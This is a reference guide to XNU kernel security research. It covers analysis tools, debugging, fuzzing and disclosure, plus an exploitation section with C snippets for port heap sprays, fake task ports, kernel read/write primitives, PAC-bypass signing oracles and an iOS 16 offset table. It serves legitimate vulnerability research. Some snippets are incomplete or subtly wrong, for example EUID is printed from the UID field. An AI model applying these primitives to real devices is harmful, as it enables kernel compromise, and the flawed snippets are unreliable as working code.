# XNU Security Research Tools & Practical Methodology

## Comprehensive Tooling Reference

---

## Part 1: Static Analysis Tools

### 1.1 IDA Pro Configuration

**Loading Kernelcache**:
```
1. File → Open → kernelcache
2. Processor: ARM Little-endian [ARM]
3. Set kernel base address (from boot logs)
4. Wait for auto-analysis (30+ minutes)
```

**Essential Plugins**:
| Plugin | Purpose | Link |
|--------|---------|------|
| ida_kernelcache | iOS kernel metadata extraction | github.com/bazad |
| VulFi | Vulnerability finder | Accenture |
| IDA Sploiter | ROP gadget search | github.com/iphelix |
| Driver Buddy | Kernel driver analysis | Cisco Talos |
| Diaphora | Binary diffing | github.com/joxeankoret |

**IDAPython Snippets**:
```python
# Find all calls to dangerous functions
dangerous = ['strcpy', 'sprintf', 'memcpy', 'memmove']
for func in dangerous:
    ea = idc.get_name_ea_simple(func)
    if ea != BADADDR:
        for xref in XrefsTo(ea):
            print(f"Call to {func} at {hex(xref.frm)}")

# Find IOConnectCallMethod handlers
for ea in Functions():
    name = idc.get_func_name(ea)
    if 'externalMethod' in name:
        print(f"IOUserClient: {name} at {hex(ea)}")
```

### 1.2 Ghidra Configuration

**XNU-Specific Setup**:
```
Language: AARCH64:LE:64:AppleSilicon
Analysis Options:
  - ARM Constant Reference Analyzer: ON
  - Decompiler Parameter ID: ON
  - Stack Analysis: ON
```

**Essential Extensions**:
| Extension | Purpose |
|-----------|---------|
| ghidra_kernelcache | iOS kernel analysis |
| SVD-Loader | Hardware register names |
| ghidra-scripts | Custom analysis scripts |

**Ghidra Python Script**:
```python
# Find potential integer overflows
from ghidra.app.decompiler import DecompInterface

def find_mul_patterns():
    decompiler = DecompInterface()
    decompiler.openProgram(currentProgram)
    
    fm = currentProgram.getFunctionManager()
    for func in fm.getFunctions(True):
        results = decompiler.decompileFunction(func, 30, monitor)
        if results.decompileCompleted():
            code = results.getDecompiledFunction().getC()
            if 'malloc' in code and '*' in code:
                print(f"Potential overflow: {func.getName()}")

find_mul_patterns()
```

### 1.3 Binary Diffing

**BinDiff Workflow**:
```bash
# Export IDB files
# In IDA: File → Produce file → Create BinExport

# Compare
bindiff --primary old.BinExport --secondary new.BinExport

# Open results in BinDiff GUI
# Focus on: Changed functions, similarity < 1.0
```

**Diaphora Workflow**:
```python
# In IDA with old binary:
# File → Script file → diaphora.py
# Export database

# Load new binary
# Import old database
# Review differences
```

**Ghidriff**:
```bash
ghidriff old_kernel new_kernel -o diff_report.html
```

### 1.4 CodeQL for XNU

**Setup**:
```bash
# Create database from XNU source
codeql database create xnu-db --language=cpp --source-root=xnu/

# Run queries
codeql query run queries/integer-overflow.ql -d xnu-db
```

**Example Query (Integer Overflow)**:
```ql
import cpp

from MulExpr mul, FunctionCall alloc
where
  alloc.getTarget().getName() = "malloc" and
  DataFlow::localFlow(DataFlow::exprNode(mul), DataFlow::exprNode(alloc.getArgument(0)))
select mul, "Potential integer overflow in size calculation"
```

---

## Part 2: Dynamic Analysis Tools

### 2.1 LLDB Kernel Debugging

**Setup on macOS**:
```bash
# Target machine boot-args
nvram boot-args="debug=0x144 kdp_match_name=en0"

# Debugger machine
xcrun lldb
(lldb) kdp-remote <target-ip>
(lldb) command script import /path/to/lldbmacros
```

**Essential Commands**:
```
# Process/task inspection
(lldb) showtask <task_ptr>
(lldb) showproc <proc_ptr>
(lldb) showallprocs

# Memory inspection
(lldb) showallzones
(lldb) zprint <zone_name>
(lldb) showallkmods

# Port inspection
(lldb) showport <port_ptr>
(lldb) showportspacetable <task_ptr>

# VM inspection
(lldb) showvmmap <task_ptr>
(lldb) pmap_walk <pmap_ptr> <vaddr>
```

**Custom LLDB Commands**:
```python
# lldbmacros extension
def show_creds(proc):
    """Show credentials for a process"""
    ucred = proc.p_ucred
    print(f"UID: {ucred.cr_uid}")
    print(f"EUID: {ucred.cr_uid}")
    print(f"GID: {ucred.cr_gid}")
```

### 2.2 DTrace

**System Call Tracing**:
```d
#!/usr/sbin/dtrace -s

syscall:::entry
/execname == "target_app"/
{
    @calls[probefunc] = count();
}

END
{
    printa(@calls);
}
```

**Kernel Function Tracing**:
```d
#!/usr/sbin/dtrace -s

fbt:mach_kernel:ipc_port_alloc:entry
{
    printf("Port alloc in %s\n", execname);
    stack();
}
```

**IOKit Tracing**:
```d
#!/usr/sbin/dtrace -s

fbt:*:*externalMethod*:entry
{
    printf("External method called by %s\n", execname);
}
```

### 2.3 Frida for Kernel Research

**User-Space Companion**:
```javascript
// Hook IOConnectCallMethod
Interceptor.attach(Module.findExportByName(null, "IOConnectCallMethod"), {
    onEnter: function(args) {
        console.log("IOConnectCallMethod");
        console.log("  connection: " + args[0]);
        console.log("  selector: " + args[1]);
        console.log("  inputCount: " + args[4]);
    }
});
```

**Kernel Module Analysis**:
```javascript
// Trace Mach messages
var mach_msg = Module.findExportByName(null, "mach_msg");
Interceptor.attach(mach_msg, {
    onEnter: function(args) {
        var header = args[0];
        var msgh_id = Memory.readU32(header.add(20));
        console.log("mach_msg id: " + msgh_id);
    }
});
```

---

## Part 3: Fuzzing Infrastructure

### 3.1 Syzkaller Setup

**Build for Darwin (experimental)**:
```bash
git clone https://github.com/google/syzkaller
cd syzkaller
make TARGETOS=darwin TARGETARCH=amd64
```

**Configuration**:
```json
{
    "target": "darwin/amd64",
    "http": "127.0.0.1:56741",
    "workdir": "/syzkaller/workdir",
    "kernel_obj": "/path/to/kernel.development",
    "syzkaller": "/syzkaller",
    "type": "isolated",
    "vm": {
        "count": 4,
        "kernel": "/path/to/kernel",
        "cmdline": "debug=0x144"
    }
}
```

**Custom Syscall Descriptions**:
```syzlang
# IOKit syscalls
iokit_user_client_trap(connection mach_port, index int32, p1 intptr, p2 intptr, p3 intptr, p4 intptr, p5 intptr, p6 intptr) int32

mach_msg(msg ptr[in, mach_msg], option flags[mach_msg_option], send_size int32, rcv_size int32, rcv_name mach_port, timeout int32, notify mach_port) int32
```

### 3.2 SockFuzzer

**Setup**:
```bash
git clone https://github.com/googleprojectzero/SockFuzzer
cd SockFuzzer
./build.sh

# Run fuzzer
./fuzz -jobs=4 corpus/
```

**Architecture**:
```
SockFuzzer
├── Converts XNU to userspace library
├── Custom syscall wrappers
├── Coverage via compiler instrumentation
└── Crash detection via sanitizers
```

### 3.3 Custom Kernel Fuzzer

**Template**:
```c
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>

void fuzz_iokit_external_method(io_connect_t conn) {
    uint64_t input[16];
    uint64_t output[16];
    uint32_t outputCnt = 16;
    
    // Mutate input
    for (int i = 0; i < 16; i++) {
        input[i] = random_uint64();
    }
    
    for (uint32_t selector = 0; selector < 100; selector++) {
        kern_return_t kr = IOConnectCallMethod(
            conn,
            selector,
            input, 16,    // scalar input
            NULL, 0,      // struct input
            output, &outputCnt,
            NULL, NULL
        );
        
        if (kr != KERN_SUCCESS && kr != kIOReturnBadArgument) {
            log_interesting(selector, input, kr);
        }
    }
}
```

---

## Part 4: Exploitation Development

### 4.1 Heap Spray Techniques

**OOL Port Spray**:
```c
#define SPRAY_COUNT 1000
#define PORTS_PER_MSG 100

mach_port_t ports[SPRAY_COUNT][PORTS_PER_MSG];

void spray_ool_ports(mach_port_t* sprayed_ports, int count) {
    for (int i = 0; i < count; i++) {
        // Allocate ports
        for (int j = 0; j < PORTS_PER_MSG; j++) {
            mach_port_allocate(mach_task_self(), 
                MACH_PORT_RIGHT_RECEIVE, &ports[i][j]);
        }
        
        // Send as OOL descriptor
        mach_msg_header_t msg;
        mach_msg_ool_ports_descriptor_t desc;
        
        desc.type = MACH_MSG_OOL_PORTS_DESCRIPTOR;
        desc.address = ports[i];
        desc.count = PORTS_PER_MSG;
        desc.deallocate = FALSE;
        desc.disposition = MACH_MSG_TYPE_MAKE_SEND;
        
        // Send to holding port
        mach_msg_send(&msg);
    }
}
```

**Pipe Buffer Spray**:
```c
int spray_pipes(size_t size, void* data, int count) {
    int pipes[count][2];
    
    for (int i = 0; i < count; i++) {
        pipe(pipes[i]);
        write(pipes[i][1], data, size);
    }
    
    return 0;
}
```

### 4.2 Fake Port Construction

**Classic Fake Task Port**:
```c
struct fake_task {
    char pad0[0x10];
    void* lock;                    // +0x10
    char pad1[0x1f8];
    void* bsd_info;                // +0x208 -> fake proc
    char pad2[0x2c0 - 0x210];
    void* itk_space;               // +0x2c0
    // ... more fields
};

struct fake_port {
    uint32_t ip_bits;              // IKOT_TASK | IO_BITS_ACTIVE
    uint32_t ip_references;
    char pad[0x58];
    void* ip_kobject;              // -> fake_task
    // ...
};

void setup_fake_port(void* buffer) {
    struct fake_port* port = buffer;
    struct fake_task* task = buffer + sizeof(struct fake_port);
    
    port->ip_bits = 0x80000002;    // IKOT_TASK | ACTIVE
    port->ip_references = 100;
    port->ip_kobject = task;
    
    task->bsd_info = task + offsetof(struct proc, p_pid) - pid_offset;
}
```

### 4.3 Kernel Read/Write Primitives

**Read via pid_for_task()**:
```c
uint32_t kread32(uint64_t addr) {
    struct fake_task task;
    memset(&task, 0, sizeof(task));
    
    // Set bsd_info so p_pid offset lands on target
    task.bsd_info = (void*)(addr - offsetof(struct proc, p_pid));
    
    // Trigger read
    int pid;
    pid_for_task(fake_task_port, &pid);
    
    return (uint32_t)pid;
}
```

**Write via mach_vm_write()**:
```c
void kwrite(uint64_t addr, void* data, size_t size) {
    mach_vm_write(kernel_task_port, addr, (vm_offset_t)data, size);
}
```

### 4.4 PAC Bypass Techniques

**Signing Oracle**:
```c
// If we have signing gadget, forge signatures
uint64_t sign_pointer(uint64_t ptr, uint64_t context) {
    // Write ptr and context to kernel memory
    kwrite(signing_input_addr, &ptr, 8);
    kwrite(signing_context_addr, &context, 8);
    
    // Trigger signing gadget
    trigger_gadget();
    
    // Read signed result
    return kread64(signing_output_addr);
}
```

**JOP Chain**:
```
Gadget 1: Load arguments
Gadget 2: Setup call
Gadget 3: Indirect branch (signed)
Gadget 4: Cleanup and continue
```

---

## Part 5: Kernel Offset Extraction

### 5.1 Static Analysis

**From Kernelcache**:
```python
# Extract structure offsets from XNU source
import re

def extract_struct_offsets(header_file):
    offsets = {}
    with open(header_file) as f:
        content = f.read()
        
    # Parse struct definitions
    struct_pattern = r'struct\s+(\w+)\s*\{([^}]+)\}'
    for match in re.finditer(struct_pattern, content):
        struct_name = match.group(1)
        members = match.group(2)
        # Calculate offsets...
    
    return offsets
```

**From KDK (Kernel Debug Kit)**:
```bash
# Download matching KDK from Apple
# Extract dSYM
dwarfdump kernel.dSYM | grep "AT_name\|AT_offset"
```

### 5.2 Dynamic Discovery

**At Runtime**:
```c
// Find kernel_task from host port
mach_port_t host = mach_host_self();
task_t kernel_task;
host_processor_set_priv(host, ..., &pset);
processor_set_tasks(pset, &tasks, &count);
// kernel_task is first in list

// Find kernel slide
uint64_t slide = find_kernel_slide();
```

### 5.3 Automated Offset Tool

**offsetfinder**:
```bash
# From kernelcache
offsetfinder kernelcache -o offsets.h

# Output:
# define OFFSET_PROC_PID 0x60
# define OFFSET_PROC_UCRED 0x100
# ...
```

---

## Part 6: Practical Methodology

### 6.1 New Target Assessment

**Checklist**:
```
□ Identify target version (iOS/macOS)
□ Obtain kernelcache
□ Check if KDK available
□ Review recent security advisories
□ Map attack surface:
  □ Syscall handlers
  □ Mach traps
  □ IOKit drivers
  □ Network stack
  □ File systems
□ Identify changed code from patches
□ Prioritize by reachability
```

### 6.2 Vulnerability Analysis

**Triage Questions**:
```
1. Is it reachable from app context?
2. What primitive does it give?
   - Info leak?
   - Bounded write?
   - Arbitrary write?
   - Code execution?
3. What constraints exist?
   - Size limits?
   - Alignment?
   - Value ranges?
4. What mitigations apply?
   - Zone isolation?
   - PAC?
   - PPL/SPTM?
```

### 6.3 Exploit Development Phases

**Phase 1: Primitive Development**
```
Goal: Achieve stable read/write
Steps:
1. Understand vulnerability trigger
2. Design heap layout
3. Implement spray
4. Build initial primitive
5. Upgrade to full R/W
```

**Phase 2: Mitigation Bypass**
```
Goal: Defeat PAC/PPL/SPTM
Steps:
1. Identify required bypasses
2. Research known techniques
3. Find applicable gadgets
4. Chain bypasses together
```

**Phase 3: Payload Execution**
```
Goal: Run arbitrary code
Steps:
1. Modify credentials (if sufficient)
2. Or: patch kernel code
3. Or: inject shellcode
4. Cleanup traces
5. Maintain stability
```

### 6.4 Responsible Disclosure

**Timeline**:
```
Day 0: Discover vulnerability
Day 1-7: Develop PoC
Day 7-14: Write report
Day 14: Submit to vendor
Day 14-90: Coordinate with vendor
Day 90+: Public disclosure (if fixed)
```

**Report Contents**:
```
1. Summary
2. Affected versions
3. Root cause analysis
4. Proof of concept
5. Impact assessment
6. Suggested fix
7. Timeline
```

---

## Part 7: Testing Infrastructure

### 7.1 Virtual Environment

**Darwin-VM Setup**:
```bash
git clone https://github.com/jprx/darwin-vm
cd darwin-vm
./install.sh

# Configure QEMU
# Enable debug kernel
# Start VM
./run.sh
```

### 7.2 Device Setup

**Jailbroken Device**:
```
1. Obtain supported device
2. Install jailbreak (checkra1n for A11-)
3. Install SSH
4. Install debug tools
5. Configure for research
```

**Needed Tools**:
```
- SSH server
- gdb/lldb stub
- cycript (optional)
- Frida server
- File transfer capability
```

### 7.3 CI/CD for Exploit Dev

**Automated Testing**:
```yaml
# .github/workflows/exploit-test.yml
name: Exploit CI
on: [push]
jobs:
  test:
    runs-on: macos-latest
    steps:
      - uses: actions/checkout@v2
      - name: Build exploit
        run: make
      - name: Run in VM
        run: ./test-in-vm.sh
      - name: Check results
        run: ./verify-results.sh
```

---

## Quick Reference

### Common Offsets (iOS 16.x)

| Structure | Field | Approximate Offset |
|-----------|-------|-------------------|
| proc | p_pid | 0x60 |
| proc | p_ucred | 0x100 |
| proc | task | 0x10 |
| task | bsd_info | 0x3a8 |
| task | itk_space | 0x330 |
| ipc_port | ip_kobject | 0x58 |
| ipc_port | ip_bits | 0x0 |
| ucred | cr_uid | 0x18 |

**Note**: Offsets vary by version. Always verify.

### Zone Sizes

| Zone | Typical Size |
|------|--------------|
| ipc.ports | 0xa8 |
| ipc.kmsg | 0x48 |
| ipc.vouchers | 0x50 |
| kalloc.16 | 0x10 |
| kalloc.32 | 0x20 |
| kalloc.48 | 0x30 |

### Useful Mach Trap Numbers

| Trap | Number |
|------|--------|
| mach_msg_trap | -31 |
| mach_reply_port | -26 |
| task_self_trap | -28 |
| host_self_trap | -29 |
| thread_self_trap | -27 |
